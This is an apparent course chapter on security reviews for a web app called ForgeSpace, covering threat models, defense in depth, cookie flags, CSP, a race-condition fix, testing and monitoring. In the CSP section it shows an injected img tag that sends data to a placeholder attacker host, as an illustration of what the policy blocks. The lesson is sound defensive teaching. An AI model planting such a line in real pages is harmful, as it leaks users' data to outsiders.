# Phase 10: Learn

## 1. Think like a burglar

When you build, you ask "how does this work?". In a safety review you ask "**how would I misuse this?**". It's a different way of looking at the same code.

A burglar doesn't start with the front door you're proud of. They walk around the house and look for the cellar window. For ForgeSpace that means:

| Question | In ForgeSpace |
|---|---|
| What's worth stealing? | AI keys, people's documents, a login |
| Where does something from outside come in? | Forms, addresses, PDFs, **answers of AI models**, the login |
| What can be used up? | Free computing hours, database space |
| What did we never look at because it was "already there"? | The settings of Supabase and Vercel |

The last line found the best one: we built a nice Google sign-in, and next to it Supabase kept a second door open the whole time, sign-up with e-mail and
password. No line of our code was wrong. This list of questions is called a **threat model**.

## 2. Walls behind walls

"We never show HTML from an AI, so why do we need more protection?" Because one day somebody makes a mistake. Good protection has several layers, and
each one assumes that the one before it failed. It's called **defense in depth**.

| If this fails… | …this still helps |
|---|---|
| Our code shows something dangerous | The browser refuses to send data to other sites (CSP) |
| Dangerous code runs in the page anyway | It can't read the login cookie (`httpOnly`) |
| Our code forgets to filter by user | The database refuses (RLS) |
| Someone gets a copy of the database | The AI keys in it are encrypted |

## 3. Cookies with a lock

A cookie is a small note that the server gives the browser, and the browser shows it with every visit. Our login is such a note. These words are on it:

| Word | Meaning |
|---|---|
| `HttpOnly` | JavaScript in the page can't read it. Only the server gets it |
| `Secure` | Only travels over https, so nobody in the café's Wi-Fi can read along |
| `SameSite=Lax` | Other websites can't send forms to us in your name |

See it yourself: open ForgeSpace, press `F12` → **Application → Cookies**. Then type `document.cookie` into the console. The login isn't in the answer.

## 4. Rules for the browser: CSP

With each page we send a header, a line the user never sees:
```
Content-Security-Policy: default-src 'self'; img-src 'self' data:; frame-ancestors 'none'; …
```
In plain words: "Load things only from us. Pictures too. No other site may show this page inside itself." If someone sneaks `<img src="https://attacker.com/?data=…">` into a
page, the browser reads the rule and doesn't load it.

**A strict rule can lock you out too.** Every tutorial says `form-action 'self'`: "forms may only be sent to us". But our sign-in button is a form that
goes to us, and we pass you on to Supabase and Google. Browsers check *every* stop. With that rule nobody on a slow connection could sign in. A test
with JavaScript switched off found it.

## 5. The race for the last seat

You learned about race conditions in Phase 7. Here's one that was still in there. The limit is 50 projects, and it's checked **after** adding:

```
Request A: adds 30 → counts: 30 → fine ✓
Request B: adds 30 → counts: 30 → fine ✓      (A isn't finished, so B can't see A's rows)
Together: 60
```
Both did everything right. They just couldn't see each other. The fix is a queue, like at the baker's:
```sql
perform pg_advisory_xact_lock(hashtextextended(ws::text, 0));  -- take a number and wait until it's your turn
```
The lock belongs to one workspace, so people don't wait for strangers. It disappears by itself when the request is done.

A test with one request after another could **never** find this. We fired 20 at the same moment.

## 6. Two kinds of tests

| | Small tests (Vitest) | Browser tests (Playwright) |
|---|---|---|
| Checks | One function | The whole site, like a user |
| Speed | 146 in 4 seconds | 9 in 30 seconds |
| Finds | Wrong logic | Things that don't fit *together* |
| When it fails, you know | Exactly where | Only that something is broken |

You want many small ones and a few big ones. This is the **test pyramid**.

A browser test reads almost like instructions for a friend:
```ts
await page.getByLabel("Name").fill("Recipe app");
await page.getByRole("button", { name: "Create project" }).click();
await expect(page.getByRole("heading", { name: "Recipe app" })).toBeVisible();
```
- `getByRole("button", { name: … })` finds the button the way a screen reader does. If the test can't find it, a blind user can't either.
- `await` waits until the step is done. Forget one, and the test runs ahead of the browser.
- `toBeVisible()` keeps looking for 5 seconds. Never write "wait 2 seconds" into a test: it's too short on a slow computer and wasted time on a fast one.

**Who tests the tests?** A test that's always green proves nothing. So we broke the site on purpose: cookie unlocked, rule removed. A good test turns red.

## 7. Pretend services

The browser tests need a login, a database and an AI. But the real ones cost requests, need secrets and are different every time. So `e2e/fake-services.mjs` plays all three. This
is called a **fake** or a **mock**.

The danger: a fake is always as friendly as you wrote it. That's why the database part is no fake. **PGlite** is the real Postgres, squeezed into a file that runs inside
Node.js, with our real migrations. And that's why you still try every phase with a real key.

## 8. After the launch: watch

- **Logs** tell you what went wrong. Ours have the place and the error code, never what a user wrote.
- **Monitoring** means that you find out before your users tell you. For us that's a five-minute look once a month and the e-mails from Supabase and GitHub.
- **Rollback** means going back to the last version that worked. First make it work again, *then* look for the mistake.
- A **runbook** holds the steps for a bad day: [runbook.md](../00-project/runbook.md).

## 9. JavaScript in this phase

**Destructuring with gaps**: take parts of a list by position, and skip one with a comma.
```js
const [, second] = ["a", "b", "c"]; // second is "b"
```

**`Object.entries` in a loop**: walk through an object as pairs.
```js
for (const [address, data] of Object.entries({ "/api/chat": 1, "/api/plan": 2 })) console.log(address, data);
```

**`Map`**: like an object, but made for adding and removing. The keys can be anything.
```js
const seats = new Map();
seats.set("A1", "Jo");
seats.get("A1");    // "Jo"
seats.delete("A1");
```

**`try` / `catch` that returns something else**:
```js
function claimsOf(text) {
  try { return JSON.parse(text); } catch { return null; } // broken text means: nobody is signed in
}
```

**Replacing a function**: functions are values, so you can swap them. `e2e/reach-fake-ai.mjs` does it with `https.request`.
```js
const realLog = console.log;
console.log = (...words) => realLog("🤖", ...words);
console.log("hi"); // 🤖 hi
console.log = realLog; // put it back
```
Great for tests, terrible in normal code: nobody expects `console.log` to do something else.
